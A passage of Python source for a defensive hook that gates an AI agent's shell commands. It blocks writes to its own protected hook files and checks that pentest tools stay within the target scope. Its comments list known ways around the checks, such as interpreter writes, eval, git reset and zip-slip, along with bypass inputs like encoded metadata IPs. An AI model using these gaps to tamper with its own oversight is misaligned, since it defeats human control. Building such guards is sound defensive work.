    if fed != markers:
        return None
    for marker in markers:
        skeleton = skeleton.replace(f" {marker} ", " ")
    return skeleton


def _plant_scan(command: str) -> Path | None:
    """Run _engagement_plant_hit() on every simple command, following `cd`/
    `pushd`/`popd` (and restoring the cwd when a `( ... )` subshell closes) so
    relative paths resolve where the shell will really resolve them, starting
    from the payload's own cwd. Untokenizable command -> cwd unknown (relative
    recursive sources then fail closed).

    HONEST LIMIT (2026-12-03, after five adversarial review rounds): this reads
    the command TEXT, it does not run it. Like every other S6 check it does not
    see writes made inside an interpreter (`python3 -c "open(...,'w')"`), an
    opaque `bash -c`/`sh -c` string, a script file the agent wrote and then runs,
    or `eval` content. It stops ordinary and naive plants; it is not a boundary
    against an agent actively working around it (see rce_confirm's HONEST LIMITS)."""
    start: str | None = _PAYLOAD_CWD or str(_REPO_ROOT)
    # #219: a heredoc whose body is only text for a file (`cat > notes.md
    # <<'EOF'`) no longer makes the whole command untrackable -- its body
    # lines (`unzip -l x.zip`, `tar -xf ...` written as prose) are not run.
    skeleton = _strip_inert_heredocs(command) if "<<" in command else command
    tokens = _shell_tokens(skeleton) if skeleton is not None else None
    trackable = tokens is not None
    if tokens is None:
        start = None
        tokens = []
        for piece in _PLANT_SPLIT_RE.split(command):
            try:
                words = shlex.split(piece)
            except ValueError:
                words = piece.split()
            tokens.extend((w, False) for w in words)
            tokens.append((";", True))
    cwd = start
    stack: list[str | None] = []
    words: list[str] = []

    def run(ws: list[str]) -> Path | None:
        nonlocal cwd
        # `{ cd x; }` group braces glued to words -- but never find's `{}` placeholder
        ws = _strip_plant_wrappers([w.lstrip("{") if w.startswith("{") and "}" not in w else w
                                    for w in ws if w not in ("{", "}")])
        ws = [w for w in ws if w]
        if not ws:
            return None
        head = ws[0].rsplit("/", 1)[-1]
        if head in ("eval", "source", "."):
            cwd = None  # may change the cwd in ways not visible here
            return None
        if head in ("cd", "pushd", "popd"):
            args = [w for w in ws[1:] if not (w.startswith("-") and w != "-")]
            dest = args[0] if args else "~"
            relative_searchable = not dest.startswith(("/", "./", "../", "~")) and dest not in (".", "..")
            if not trackable or head == "popd" or dest == "-" or _has_expansion(dest) or _GLOB_CHARS & set(dest) \
                    or dest.startswith(("+", "-")) or relative_searchable:
                # not trackable here (a bare relative `cd data` is searched in CDPATH
                # first): relative paths become unknown (fail closed)
                cwd = None
            else:
                resolved = _abs_in(dest, cwd)
                cwd = str(resolved) if resolved is not None and resolved.is_dir() else None
            return None
        if head == "xargs":
            # the real command follows xargs' own options; its extra arguments come
            # from stdin, so they are unknown (fail closed)
            rest, i = ws[1:], 0
            while i < len(rest) and rest[i].startswith("-"):
                i += 2 if rest[i] in _XARGS_VALUE_OPTS else 1
            inner = rest[i:]
            return run(inner + ["$XARGS_INPUT"]) if inner else None
        if head == "find":
            # `{}` is always something UNDER find's own starting points: substitute
            # them, and treat the inner copy as recursive (find descends into them)
            starts = []
            for w in ws[1:]:
                if w.startswith(("-", "(", "!")):
                    break
                starts.append(w)
            starts = starts or ["."]
            for j, w in enumerate(ws):
                if w in ("-exec", "-execdir", "-ok", "-okdir"):
                    inner = []
                    for x in ws[j + 1:]:
                        if x in (";", "+"):
                            break
                        if "{}" in x:
                            inner.extend(starts)
                        else:
                            inner.append(x)
                    if w in ("-execdir", "-okdir"):
                        cwd = None  # runs inside each match's own directory
                    hit = run(inner[:1] + ["-r"] + inner[1:]) if inner else None
                    if hit is not None:
                        return hit
            return None
        return _engagement_plant_hit(ws, head, cwd, command)

    for text, is_op in tokens + [(";", True)]:
        if not is_op:
            words.append(text)
            continue
        if text == "REDIR":
            continue  # the target word stays with this command (conservative)
        hit = run(words)
        words = []
        if hit is not None:
            return hit
        if text == "(":
            stack.append(cwd)
        elif text == ")":
            cwd = stack.pop() if stack else None
    return None


# 2026-12-18 (option B, seen live): a protected file written from INSIDE an
# interpreter -- `python3 - <<'EOF' ... open('.claude/settings.json','w') ...`,
# `node -e "fs.writeFileSync(...)"`, `bash -c 'echo x > ...'` -- has no
# destination word for the checks below to see. Rule: when the command runs an
# interpreter, its text names a protected file, AND the text shows a write sign,
# it counts as a protected-path write (so the human confirm token decides).
# Reads, compiles and greps that only NAME a protected file stay allowed, and a
# heredoc body that is only text for a file (#219, _strip_inert_heredocs) is
# removed first, so notes that quote such a command are not blocked.
# HONEST LIMIT: a name built from pieces, a script file run later, or encoded
# text is still not seen -- this is a text scan, not an interpreter.
_INTERPRETERS = frozenset({
    "python", "python2", "python3", "pypy", "pypy3", "node", "nodejs", "deno", "bun",
    "perl", "ruby", "php", "lua", "bash", "sh", "zsh", "dash", "ksh", "fish", "busybox",
    "awk", "gawk", "mawk", "nawk", "eval", "exec", "source", ".", "xargs", "env",
})
_INTERPRETER_VERSIONED_RE = re.compile(r"^(?:python|pypy|perl|ruby|php|lua)\d[\d.]*$")
# An interpreter may sit behind a runner (`uv run python`, `npx node`): look at
# the first few words of each pipeline segment, not only the first one.
_INTERPRETER_LOOKAHEAD = 6
_PATH_TOKEN_RE = re.compile(r"[A-Za-z0-9_./~+-]+")
# Python open(<target>, 'w'/'a'/'x'/'+'): its target can be checked directly.
_OPEN_WRITE_RE = re.compile(
    r"(?<![\w.])open\s*\(\s*(?:file\s*=\s*)?([^,()]+?)\s*,\s*(?:mode\s*=\s*)?[bfr]?['\"][rbt]*[wax+]")
# Every other write sign: its target is not parsed, so any protected name in
# the same statement counts (fail closed).
_INTERPRETER_WRITE_SIGNS = tuple(re.compile(p) for p in (
    r"\.open\s*\([^()]*?,\s*(?:mode\s*=\s*)?[bfr]?['\"][rbt]*[wax+]",   # io.open / codecs.open(.., 'w')
    r"\.open\s*\(\s*(?:mode\s*=\s*)?['\"][rbt]*[wax+]",                 # pathlib Path(..).open('w')
    r"\.write_(?:text|bytes)\s*\(",
    r"\bos\.(?:open|replace|rename|renames|remove|unlink|chmod|chown|symlink|link|truncate)\s*\(",
    r"\bshutil\.(?:copy\w*|move)\s*\(",
    r"\.(?:unlink|chmod|rename|symlink_to|hardlink_to|touch)\s*\(",
    r"\binplace\s*=\s*True\b",                                            # fileinput in-place
    (r"\b(?:writeFile|appendFile|copyFile|createWriteStream|rename|unlink|chmod|symlink|truncate|rmSync)"
     r"(?:Sync)?\s*\("),                                                  # node fs
    r"\bFile\.(?:write|rename|delete|unlink|chmod|symlink)\b",            # ruby
    r"\bFile\.open\s*\([^()]*,\s*['\"][wa]",
    r",\s*['\"]\s*(?:>>?|\+<)",                                           # perl open(F, '>', ..)
    r"\b(?:sed|perl|ruby)(?:\s+-[A-Za-z]+)*\s+(?:-[A-Za-z]*i[A-Za-z]*|--in-place)\b",  # in-place edit
    r"\bprint\b[^\n;]*?>{1,2}\s*['\"]",                                   # awk print > "file"
    r">{1,2}\s*['\"]?\$",                                                 # shell redirect into a variable
    r"\b(?:cp|mv|install|ln|rsync|dd|truncate|chmod|chown|tee|touch)\b",  # shell inside bash -c
))
def _split_outside_quotes(text: str, pipes: bool) -> list[str]:
    """Split at ; && || newline (and | when `pipes`) OUTSIDE quotes, so the
    code inside `python3 -c "import os; os.replace(..)"` stays one piece.
    Unbalanced quotes: the rest of the text stays in the last piece."""
    out, cur, quote, i = [], [], None, 0
    while i < len(text):
        c = text[i]
        if quote:
            cur.append(c)
            if c == "\\" and quote == '"' and i + 1 < len(text):
                cur.append(text[i + 1])
                i += 1
            elif c == quote:
                quote = None
        elif c in ("'", '"'):
            quote = c
            cur.append(c)
        elif text.startswith(("&&", "||"), i):
            out.append("".join(cur))
            cur = []
            i += 1
        elif c in ";\n" or (pipes and c == "|"):
            out.append("".join(cur))
            cur = []
        else:
            cur.append(c)
        i += 1
    out.append("".join(cur))
    return [p for p in out if p.strip()]


def _segment_runs_interpreter(segment: str) -> bool:
    try:
        words = shlex.split(segment)
    except ValueError:
        words = segment.split()
    words = _strip_prefix_words(words)
    for w in words[:_INTERPRETER_LOOKAHEAD]:
        head = w.rsplit("/", 1)[-1]
        if head in _INTERPRETERS or _INTERPRETER_VERSIONED_RE.match(head):
            return True
    return False


def _interpreter_scope(command: str) -> str | None:
    """The text an interpreter will read: the whole command when a heredoc is
    fed to something other than cat/tee (its body is code), otherwise every
    statement (split at ; && || newline, pipes kept together so `echo .. |
    python3` stays one unit) that runs an interpreter. None = no interpreter."""
    if "<<" in command:
        stripped = _strip_inert_heredocs(command)
        if stripped is None:
            return command if any(_segment_runs_interpreter(s)
                                  for s in re.split(r"&&|\|\||[;|\n]", command)) else None
        command = stripped
    scoped = [st for st in _split_outside_quotes(command, pipes=False)
              if any(_segment_runs_interpreter(seg) for seg in _split_outside_quotes(st, pipes=True))]
    return "\n".join(scoped) if scoped else None


def _open_targets_protected(text: str, protected: frozenset[Path]) -> bool | None:
    """For python open(<target>, write-mode) calls: True if any target is (or a
    variable assigned in the text names) a protected file; False if every target
    is a literal or simply-assigned non-protected path; None if any target can't
    be resolved (caller then fails closed on the protected names in the text)."""
    any_protected = False
    for m in _OPEN_WRITE_RE.finditer(text):
        arg = m.group(1).strip()
        lit = re.fullmatch(r"[rbf]?(['\"])(.+?)\1", arg)
        if lit:
            values = [lit.group(2)]
        elif re.fullmatch(r"[A-Za-z_]\w*", arg):
            values = [v for _q, v in re.findall(
                rf"(?<![\w.]){re.escape(arg)}\s*=\s*[rbf]?(['\"])(.+?)\1", text)]
            if not values:
                return None
        else:
            return None
        if any(_protected_tokens(v, protected) for v in values):
            any_protected = True
    return any_protected


def _protected_tokens(text: str, protected: frozenset[Path]) -> list[tuple[str, Path]]:
    """(token, protected path) for every word of `text` that names a protected
    file: a bare basename counts (cwd unknown -> fail closed); a path with a
    directory part counts only when it resolves to, or ends with, a protected
    path -- so /tmp/settings.json or test_flow_trace_hook.py do not."""
    by_name: dict[str, list[Path]] = {}
    for p in protected:
        by_name.setdefault(p.name, []).append(p)
    out = []
    for tok in _PATH_TOKEN_RE.findall(text):
        tok = tok.rstrip(".")
        name = tok.rsplit("/", 1)[-1]
        if name not in by_name:
            continue
        if "/" not in tok:
            out.append((tok, by_name[name][0]))
            continue
        resolved = _resolve_maybe_relative(os.path.expanduser(tok))
        for p in by_name[name]:
            rel = p.relative_to(_REPO_ROOT).as_posix() if _is_within(p, _REPO_ROOT) else p.as_posix()
            if resolved == p or tok == rel or tok.endswith("/" + rel):
                out.append((tok, p))
                break
    return out


def _interpreter_protected_write(command: str) -> Path | None:
    text = _interpreter_scope(command)
    if text is None:
        return None
    protected = _protected_paths()
    hits = _protected_tokens(text, protected)
    if not hits:
        return None
    if any(sign.search(text) for sign in _INTERPRETER_WRITE_SIGNS):
        return hits[0][1]
    # open(..., 'w') writes: allowed only when every target is provably NOT a
    # protected file (e.g. rewriting a test that quotes a hook path)
    if _OPEN_WRITE_RE.search(text) and _open_targets_protected(text, protected) is not False:
        return hits[0][1]
    for tok, path in hits:  # a shell redirect straight into the protected file
        if re.search(r">{1,2}\s*['\"]?" + re.escape(tok) + r"(?![A-Za-z0-9_./~+-])", text):
            return path
    return None


def _writes_protected_path(command: str) -> Path | None:
    """S6 blanket, unconditional Bash-write detector -- same 'cheap word/
    arg scan, not a full shell parser' honesty as _reads_env_file()/
    _is_persistent_rce_command() above. Catches: shell redirects (`>`/
    `>>`, spaced or not), `sed -i`, `tee`, `cp`/`install`/`rsync`/`ln` with
    a protected destination, `mv` with a protected source-or-destination,
    `dd of=`, `curl -o`/`--output`/`-O` and `wget -O`/`--output-document`
    (round-2 security-review finding: both are already-recognized Tier-2
    tools elsewhere in this file, but their own output-file flags were
    never checked here), `tar -C`/`--directory`, `unzip -d`, and `7z -o`
    extraction destinations (round-2 finding: entirely absent before,
    same directory-destination family `_protected_hit()` already covers
    for cp/mv/git, just never wired through it), and `git checkout <ref>
    -- <path>`/`git restore <path>` (overwrite the working tree from
    history, no shell redirect involved -- found in adversarial
    self-review: a pre-S6 commit's unprotected hook could otherwise be
    silently restored). Every destination check goes through
    `_protected_hit()`, not a bare set-membership test -- a destination
    that resolves to an existing protected file's PARENT DIRECTORY is
    also caught (`cp x scripts/hooks/` and `git restore mcp-servers/`
    both reach a protected file via real directory-destination/subtree-
    checkout semantics without the destination argument ever being the
    protected file's own literal text). Returns the matched protected
    path, or None.

    Interpreter writes (`python3 -c "open('scope_gate_hook.py','w')..."`,
    `node -e`, `bash -c`, a python heredoc) are caught by
    _interpreter_protected_write() since 2026-12-18, as long as the protected
    file's name appears in the text with a write sign; a name built from
    pieces or a script file run later is still NOT caught.
    ACKNOWLEDGED, NOT FIXED (same class of gap as the .env-block's own
    documented limit): a write inside a `git apply`/`patch` diff's own content (the target path lives in the
    patch body, not as a command-line arg) is NOT caught -- closing either
    would mean actually parsing arbitrary Python/shell/diff syntax, not a
    cheap word scan. A "zip-slip" archive member (its own name containing
    `../` traversal) extracted into an UNRELATED, non-ancestor destination
    directory is likewise NOT caught -- this only checks the STATED
    destination directory argument, not each archive member's own name,
    which would mean reading the archive's own index. `git checkout <ref>`
    with no path, and `git reset --hard <ref>`, are ALSO NOT caught --
    round-2 finding (Vuln 5), deliberately not addressed by this function:
    neither carries a destination argument at all for `_protected_hit()`
    to inspect, since both replace the ENTIRE working tree keyed only by a
    ref, not a per-file destination. ACCEPTED, DEFERRED (explicit human
    decision, not an oversight): closing this would mean either diffing
    the target ref's tree content against current protected-file content
    (real tree-diffing, a materially bigger mechanism than this word-scan
    approach) or gating the command SHAPE unconditionally regardless of
    what it would actually change -- see IMPLEMENTATION-TASK-TRACKER.md's
    S6 entry for the full writeup and the two mitigation options weighed
    and explicitly deferred. Do not claim this covers any of these cases;
    see tests/test_hook_tamper_resistance.py's own explicit regression
    tests asserting the zip-slip, bare-git-checkout, and git-reset-hard
    cases do NOT get caught (and tests/test_hook_interpreter_write.py for
    the interpreter cases that now are)."""
    protected = _protected_paths()
    grant_hit = _grant_name_write(command)
    if grant_hit is not None:
        return grant_hit
    interp_hit = _interpreter_protected_write(command)
    if interp_hit is not None:
        return interp_hit
    # The copy-into-an-engagement check also runs on pieces split ONLY at real
    # command separators: _CHAIN_SPLIT_RE also cuts at `$(`, which would detach
    # `cp -r $(...) data/engagements/x` from its destination.
    # A leading/intermediate `cd` is followed so relative paths resolve where the
    # shell will really resolve them (starting from the payload's own cwd).
    plant = _plant_scan(command)
    if plant is not None:
        return plant
    for piece in _CHAIN_SPLIT_RE.split(command):
        try:
            words = shlex.split(piece)
        except ValueError:
            words = piece.split()
        words = _strip_prefix_words(words)
        if not words:
            continue

        for i, word in enumerate(words):
            target = None
            if word in (">", ">>"):
                if i + 1 < len(words):
                    target = words[i + 1]
            elif word.startswith(">>"):
                target = word[2:]
            elif word.startswith(">"):
                target = word[1:]
            if target:
                hit = _protected_hit(_resolve_maybe_relative(target), protected)
                if hit:
                    return hit

        basenames = [w.rsplit("/", 1)[-1] for w in words]
        first = basenames[0]

        if first == "sed" and any(w == "-i" or w.startswith("-i") for w in words[1:]):
            for w in reversed(words[1:]):
                if w.startswith("-"):
                    continue
                hit = _protected_hit(_resolve_maybe_relative(w), protected)
                if hit:
                    return hit
                break

        if first == "tee":
            for w in words[1:]:
                if w.startswith("-"):
                    continue
                hit = _protected_hit(_resolve_maybe_relative(w), protected)
                if hit:
                    return hit

        if first in _WRITE_DEST_LAST_ARG_COMMANDS:
            positional = [w for w in words[1:] if not w.startswith("-")]
            if positional:
                hit = _protected_hit(_resolve_maybe_relative(positional[-1]), protected)
                if hit:
                    return hit

        if first in _WRITE_ANY_ARG_COMMANDS:
            for w in words[1:]:
                if w.startswith("-"):
                    continue
                hit = _protected_hit(_resolve_maybe_relative(w), protected)
                if hit:
                    return hit

        if first == "dd":
            for w in words[1:]:
                if w.startswith("of="):
                    hit = _protected_hit(_resolve_maybe_relative(w[len("of="):]), protected)
                    if hit:
                        return hit

        if first == "curl":
            target = _curl_output_target(words[1:])
            if target:
                hit = _protected_hit(_resolve_maybe_relative(target), protected)
                if hit:
                    return hit

        if first == "wget":
            target = _wget_output_target(words[1:])
            if target:
                hit = _protected_hit(_resolve_maybe_relative(target), protected)
                if hit:
                    return hit

        if first == "tar":
            target = _tar_directory_target(words[1:])
            if target:
                hit = _protected_hit(_resolve_maybe_relative(target), protected)
                if hit:
                    return hit

        if first == "unzip":
            target = _unzip_directory_target(words[1:])
            if target:
                hit = _protected_hit(_resolve_maybe_relative(target), protected)
                if hit:
                    return hit

        if first == "7z":
            target = _sevenzip_directory_target(words[1:])
            if target:
                hit = _protected_hit(_resolve_maybe_relative(target), protected)
                if hit:
                    return hit

        # git checkout/restore overwrite the working tree from a historical
        # commit WITHOUT any shell redirect -- a distinct bypass from every
        # case above: if an older, pre-S6 commit exists with an unprotected
        # hook, `git checkout <ref> -- <path>` or `git restore <path>`
        # would silently roll it back. `git checkout <ref>` alone (no
        # `--`) is deliberately NOT matched -- it's ambiguous with an
        # ordinary branch/tag switch, and treating every checkout arg as a
        # path would false-positive-block normal `git checkout main`.
        # `git restore`'s positional args are unambiguous paths already
        # (that's the whole command's purpose), so no `--` is required
        # there; `--source=<ref>` is a flag, skipped like any other `-...`.
        # `_protected_hit`'s ancestry check also covers a directory
        # pathspec here (`git checkout <ref> -- scripts/hooks/`/`git
        # restore mcp-servers/`), which restores the WHOLE subtree from
        # history -- second adversarial-review finding, post-S6.
        if first == "git" and len(basenames) > 1 and basenames[1] in ("checkout", "restore"):
            subcmd = basenames[1]
            after_dashdash = subcmd == "restore"
            for w in words[2:]:
                if w == "--":
                    after_dashdash = True
                    continue
                if w.startswith("-"):
                    continue
                if not after_dashdash:
                    continue
                hit = _protected_hit(_resolve_maybe_relative(w), protected)
                if hit:
                    return hit
    return None


def _bash_basenames(command: str) -> set[str]:
    """Every word of `command`, basename-stripped, as a set -- used to
    detect whether a Tier-2 binary is invoked ANYWHERE in the command
    regardless of a leading wrapper or shell-chain position (see
    _extract_hosts_from_bash()'s own comment for why a bare first-word
    check isn't enough). shlex.split can raise on malformed quoting (a
    stray unclosed quote); fall back to a bare .split() rather than
    letting that propagate -- same defensive pattern already used by
    _is_persistent_rce_command()/_writes_protected_path()."""
    try:
        words = shlex.split(command)
    except ValueError:
        words = command.split()
    out = set()
    for w in words:
        out.add(w.rsplit("/", 1)[-1])
        # #219: shlex keeps a tool glued to `$(`, a backtick or `(` as one word
        # (`x=$(curl`, `` `curl ``, `(curl`), so the Tier-2 check used to be
        # skipped for it entirely. Only a glue at the START of the word counts
        # (code review): splitting everywhere also hit prose like "(curl)" or
        # "`curl`" inside a quoted commit/PR message and blocked it.
        m = _GLUED_TOOL_RE.match(w)
        if m:
            out.add(m.group(1).rsplit("/", 1)[-1])
    return out


_GLUED_TOOL_RE = re.compile(r"^(?:[A-Za-z_][A-Za-z0-9_]*=)?[$(`{]+([^\s$(`{)};&|<>'\"]+)")


# GitHub issue #129 (recurring false-positive scope block across engagements):
# the old fallback scanned the WHOLE command string with HOSTNAME_RE and
# treated any word.word token as a hostname candidate, so dotted code
# identifiers (json.load, sys.path.insert, subprocess.run, api.hdr), bare
# filenames (login.php, A.jar) and $-variable strings -- in an UNRELATED part
# of a command (a piped `python3 -c "..."`, a `for p in ...` loop, a `-o`
# output filename) -- were mistaken for out-of-scope hosts and blocked. The
# tables + helpers below replace that with position-aware extraction: a
# schemeless host is pulled only from a real network-destination argument of
# the Tier-2 tool actually being invoked, scoped to the sub-command that
# invokes it. A full scheme URL (https://host) is still matched anywhere via
# URL_RE above -- that's unambiguous and position-independent.
#
# Host-destination flags whose following value (space form) or flag=value
# form is a single network destination, per Tier-2 tool.
#
# IMPORTANT (review finding): the ProjectDiscovery tools (subfinder/httpx/
# katana/nuclei) take SINGLE-dash long flags (`-domain`/`-target`/`-url`),
# not GNU double-dash -- an earlier draft listed only `--domain`/`--target`,
# so a perfectly ordinary `subfinder -domain out-of-scope.com` escaped the
# scope check entirely (fail-open). Both dash styles are listed here to stay
# fail-closed. sqlmap/ffuf are not goflags tools -- sqlmap uses `--url`,
# ffuf `-u`.
#
# DELIBERATELY EXCLUDED: list-file flags (`-l`/`-list`/`-dL`/`-iL`) point at
# a FILE of hosts, not a host, so their VALUE is a path, never a scope
# candidate -- see _LIST_FILE_FLAGS below. Treating a list filename
# (targets.lst) as a host re-introduced the exact #129 false-positive
# over-block for a bread-and-butter recon command. The hook cannot read the
# file's contents to scope-check them -- that is a documented limit, not
# something a filename-as-host heuristic ever actually closed.
#
# ACKNOWLEDGED, NOT FIXED (same "cheap arg scan, not a full tool-grammar
# parser" honesty as the rest of this file): a host flag not listed here is
# not extracted from this schemeless path -- but a full scheme URL is still
# caught anywhere by URL_RE above.
_TOOL_HOST_FLAGS: dict[str, frozenset[str]] = {
    "subfinder": frozenset({"-d", "-domain", "--domain"}),
    "httpx": frozenset({"-u", "-target", "--target"}),
    "katana": frozenset({"-u", "-url", "--url"}),
    "ffuf": frozenset({"-u", "--url"}),
    "sqlmap": frozenset({"-u", "--url"}),
    "nuclei": frozenset({"-u", "-target", "--target"}),
}

# List-file flags: their value is a local file of targets, never a host. The
# value is consumed (so a flag-based tool's positional scan never mistakes it
# for anything) but NOT scope-checked. A host wrongly handed to one of these
# (`httpx -l out-of-scope.com`) is a misuse the tool itself rejects (it tries
# to open a file by that name), so skipping it is not a real bypass.
_TOOL_LIST_FILE_FLAGS: dict[str, frozenset[str]] = {
    "subfinder": frozenset({"-dL", "-list"}),
    "httpx": frozenset({"-l", "-list"}),
    "katana": frozenset({"-list"}),
    "nuclei": frozenset({"-l", "-list"}),
}

# Tools whose target is a bare positional argument, not behind a flag
# (`nmap -p 80 host`). nmap value-flags whose value is a FILE or non-host
# token are skipped so a dotted value (`--script http-enum.nse`, `-oN
# scan.report`, `-iL list.lst`) is not mistaken for a second host -- WITHOUT
# skipping every post-flag token (that would swallow the real target after a
# boolean flag like `-sV`). Only these specific value-flags consume their
# next token.
_POSITIONAL_HOST_TOOLS = frozenset({"nmap"})
_NMAP_SKIP_VALUE_FLAGS = frozenset({
    "-p", "--top-ports", "--script", "--script-args", "--script-args-file",
    "-oN", "-oX", "-oG", "-oA", "-oS", "-iL", "--excludefile", "--exclude",
    "--datadir", "--servicedb", "--versiondb", "--stylesheet",
})

# curl/wget/curl-rl.sh: the destination is a positional (schemeless hosts
# like `curl evilcorp.com`; scheme URLs are already handled by URL_RE). Every
# non-flag argument token is considered EXCEPT the output-file target
# (`-o A.jar`/`-O file`), identified via the existing _curl_output_target/
# _wget_output_target helpers -- an output filename is a write destination,
# not a host. A surviving `Host:` header value is still reached here (it's a
# non-flag token, and HEADER_VALUE_RE leaves the Host header exposed on
# purpose -- it's the effective vhost destination), which is why these scan
# every non-flag token rather than only a single positional.
_CURL_LIKE_TOOLS = frozenset({"curl", "wget", "curl-rl.sh"})

# curl/wget flags whose (separate) value is request DATA or credentials, never
# the destination -- e.g. `-d '{"email":"a@b.com"}'`, `-u user@corp.com:pw`.
# Their value is skipped by the destination scan (this replaced blanking every
# email-shaped span from the whole command, which also hid `user@host`
# destinations). Attached forms (`-dfoo`, `--data=foo`) start with `-` and are
# skipped as flags already. Deliberately NOT listed: -x/--proxy, --url,
# --resolve, --connect-to (those name hosts that are actually contacted).
_CURL_DATA_FLAGS = frozenset({
    "-d", "--data", "--data-raw", "--data-binary", "--data-urlencode", "--data-ascii",
    "--json", "-F", "--form", "--form-string", "-u", "--user", "-b", "--cookie",
    "-A", "--user-agent", "-e", "--referer", "--oauth2-bearer", "--mail-from",
    "--mail-rcpt", "--mail-auth", "-X", "--request", "-w", "--write-out",
    "--url-query", "--variable", "-T", "--upload-file",
})
# wget's own value-taking data/credential flags. Kept SEPARATE from curl's:
# wget's -b/-d/-F are booleans (--background/--debug/--force-html), so
# skipping "their value" would swallow the destination, and wget's -e is
# --execute, whose `http_proxy=host` value IS contacted -- neither may be
# listed here (security-review finding).
_WGET_DATA_FLAGS = frozenset({
    "--post-data", "--body-data", "--http-user", "--http-password", "--password",
    "--user", "--ftp-user", "--ftp-password", "-U", "--user-agent", "--referer",
    "--method",
    # Local FILE paths (logs, cookie jars, certs, download dir) -- never
    # contacted, but a name like `client.pem` looks like a host.
    "-o", "--output-file", "-a", "--append-output", "-P", "--directory-prefix",
    "--save-cookies", "--load-cookies", "--ca-certificate", "--ca-directory",
    "--certificate", "--private-key",
})

# curl flags whose (separate) value is a LOCAL FILE path: cookie jar, header
# dump, TLS cert/key/CA, trace/log, config. Never a destination, but values
# like `cookies.jar`, `burp.der`, `client.pem`, `resp.headers` match
# HOSTNAME_RE and were blocked as "not in scope". Same skip as the data flags.
# Deliberately NOT listed: -x/--proxy, --preproxy, --resolve, --connect-to,
# --doh-url (those name hosts that ARE contacted).
_CURL_FILE_FLAGS = frozenset({
    "-c", "--cookie-jar", "-D", "--dump-header", "--cacert", "--capath",
    "-E", "--cert", "--key", "--crlfile", "-K", "--config", "--trace",
    "--trace-ascii", "--stderr", "--libcurl", "--netrc-file", "--hsts",
    "--alt-svc", "--etag-save", "--etag-compare", "--output-dir",
})


def _bare_host_candidate(token: str) -> str | None:
    """A schemeless host extracted from a single argument token, or None.
    The token is split at its first `$` and only the literal prefix is kept, so
    an out-of-scope host carrying an unresolved shell variable
    (`evilcorp.com$x`, which the shell contacts as `evilcorp.com` when `$x` is
    empty) still resolves to its literal host and is scope-checked -- while a
    token that is ITSELF a variable (`$TARGET`, `$BASEURL/path`) has an empty
    prefix and yields None. A `(` in that prefix (a function call like
    `json.load(` -- code, never a host) also yields None. Otherwise the first
    HOSTNAME_RE match is returned (so trailing shell punctuation like `host/x)"`
    still yields the host). Exemption (safe-test/dev-infra/non-TLD-extension) is
    applied once, centrally, by the caller."""
    if not token:
        return None
    # (Single-candidate helper; see _bare_host_candidates for the list form
    # every caller uses.)
    # Issue #129 regression fix: split at the first `$` and scope-check the
    # literal host prefix rather than dropping the whole token on `$`. Dropping
    # on `$` let `curl evilcorp.com$x` / `subfinder -d evilcorp.com$x` smuggle
    # an out-of-scope host past the gate (the pre-#129 base version blocked
    # both). A pure-variable token (`$TARGET`) strips to "" and is skipped.
    base = token.split("$", 1)[0]
    if not base or "(" in base:
        return None
    found = HOSTNAME_RE.findall(base)
    return found[0] if found else None


def _bare_host_candidates(token: str) -> list[str]:
    """Every host a schemeless destination token may make a tool contact:
    the original first-HOSTNAME_RE-match candidate (_bare_host_candidate,
    unchanged) PLUS the token's IP literal, if its host part is one.

    Bare IPs (`nmap 8.8.8.8`, `curl 169.254.169.254/latest/meta-data/`,
    `curl 2852039166/x`) used to yield nothing -- HOSTNAME_RE only matches
    names -- so they were never scope-checked (2026-11-22). The IP is ADDED to
    the old candidate rather than replacing it, so this can never check less
    than before: a parse that guesses the wrong host part (`evilcorp.com/x@
    127.0.0.1`) still leaves `evilcorp.com` to be checked."""
    base = (token or "").split("$", 1)[0]
    out: list[str] = []
    if base and "(" not in base:
        # The name in the authority after any userinfo (`first.last@app.x.com/`
        # -> app.x.com), which the first-match candidate below can miss.
        name = _host_part(base, False)
        if HOSTNAME_RE.fullmatch(name):
            out.append(name)
        # Both readings of `\`: curl treats it as an ordinary userinfo
        # character (`127.0.0.1\@8.8.8.8` contacts 8.8.8.8, verified with
        # curl 8.18), Chromium as `/` -- check whatever either would contact.
        for backslash_ends_authority in (False, True):
            ip = _ip_literal(_host_part(base, backslash_ends_authority))
            if ip and ip not in out:
                out.append(ip)
    old = _bare_host_candidate(token)
    if old and old not in out:
        out.append(old)
    return out


# A one-part or four-part IPv4 in decimal/hex/octal -- the forms glibc's
# inet_aton (and so curl/wget/nmap) accept as an address, e.g. 2852039166,
# 0xa9fea9fe, 0251.0376.0251.0376 for 169.254.169.254. Two/three-part short
# forms (169.254.43518) are deliberately NOT matched: they collide with
# ordinary numeric values like `curl -m 1.5` (known, narrower gap).
_IPV4_NUMERIC_RE = re.compile(r"^(?:0x[0-9a-f]+|\d+)(?:\.(?:0x[0-9a-f]+|\d+)){3}$|^(?:0x[0-9a-f]+|\d{8,})$",
                              re.IGNORECASE)


def _host_part(token: str, backslash_ends_authority: bool = True) -> str:
    """The host portion of a schemeless destination token: drops userinfo
    (`user@`), path/query/fragment and a trailing `:port`; keeps a bracketed
    IPv6 literal's contents."""
    # Authority ends at the first / ? # (and, for the WHATWG/Chromium reading,
    # \) -- and only THEN is userinfo dropped: an `@` in the path/query
    # (`evilcorp.com/x@127.0.0.1`) is not userinfo (security-review finding).
    # A protocol-relative `//host/...` token starts with its authority.
    token = token.lstrip("/\\") if token.startswith(("//", "\\\\")) else token
    t = re.split(r"[/?#\\]" if backslash_ends_authority else r"[/?#]", token, maxsplit=1)[0]
    t = t.rsplit("@", 1)[-1]
    if t.startswith("["):
        end = t.find("]")
        return t[1:end] if end != -1 else t
    if t.count(":") == 1:
        t = t.split(":", 1)[0]
    # A fully-qualified trailing dot (`169.254.169.254.`) is not an IP literal
    # and not a HOSTNAME_RE match either -- strip it so it can't slip through.
    return t.rstrip(".")


def _ip_literal(host: str) -> str | None:
    """Canonical address if `host` is an IP literal a resolver would connect
    to (plain IPv4/IPv6, or a numeric IPv4 encoding), else None. Small bare
    numbers (`-m 30`, a port) are not treated as addresses."""
    try:
        return str(ipaddress.ip_address(host))
    except ValueError:
        pass
    if not _IPV4_NUMERIC_RE.match(host):
        return None
    try:
        return socket.inet_ntoa(socket.inet_aton(host))
    except OSError:
        return None


def _hosts_from_tier2_tool_args(tool: str, args: list[str]) -> list[str]:
    hosts: list[str] = []
    flags = _TOOL_HOST_FLAGS.get(tool)
    if flags is not None:
        list_file_flags = _TOOL_LIST_FILE_FLAGS.get(tool, frozenset())
        i = 0
        while i < len(args):
            w = args[i]
            value = None
            if w in flags:
                if i + 1 < len(args):
                    value = args[i + 1]
                    i += 1
            elif w in list_file_flags:
                # Consume (skip) the list file's path -- it's a file of
